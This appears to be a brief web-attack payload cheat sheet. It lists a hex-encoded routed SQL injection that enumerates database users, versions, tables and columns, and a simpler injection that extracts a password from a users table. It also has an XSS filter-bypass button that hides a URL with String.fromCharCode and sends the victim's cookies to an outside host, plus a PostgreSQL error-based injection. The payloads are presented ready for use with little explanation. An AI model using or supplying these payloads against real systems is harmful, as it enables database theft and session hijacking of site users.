# routed sqli
## [securityIdiots](http://securityidiots.com/Web-Pentest/SQL-Injection/routed_sql_injection.html)
a' union select 0x2720756e696f6e2073656c65637420636f6e636174283078346536313664363532303361336132303561363536653363363237323365353537333635373232303361336132302c7573657228292c307833633632373233653434363232303361336132302c446174616261736528292c30783363363237323365353636353732373336393666366532303361336132302c76657273696f6e28292c307833633632373233652c6d616b655f73657428362c403a3d307830612c2873656c65637428312966726f6d28696e666f726d6174696f6e5f736368656d612e636f6c756d6e73297768657265287461626c655f736368656d61213d307836393665363636663732366436313734363936663665356637333633363836353664363129616e64403a3d6d616b655f736574283531312c402c307833633663363933652c7461626c655f6e616d652c636f6c756d6e5f6e616d6529292c4029292c3223-- -

after hex-decode

`' union select concat(Name :: Zen<br>User :: ,user(),<br>Db :: ,Database(),<br>Version ::,version(),
<br>,make_set(6,@:=0x0a,(select(1)from(information_schema.columns)
where(table_schema!=information_schema)and
@:=make_set(511,@,<li>,table_name,column_name)),@)),2#`

`' union select concat(user(),Database(),version(),make_set(6,@:=0x0a,(select(1)from(information_schema.columns) where(table_schema!=information_schema)and @:=make_set(511,@,<li>,table_name,column_name)),@)),2`

## simpleWay
`1' union select 0x2720756E696F6E2073656C65637420312C70617373776F72642066726F6D207573657273206C696D697420302C3123 -- -`

after hex-decode
`' union select 1,password from users limit 0,1#`

# xss filter bypass
<button autofocus onfocus=window.location=String.fromCharCode(104,116,116,112,58,47,47,49,48,46,49,48,46,49,48,46,49,47,49,46,112,104,112)+document+String.fromCharCode(46)+cookie>Base64</button>

# error-based postgresql
order=,(select cast(version() as numeric)) ASC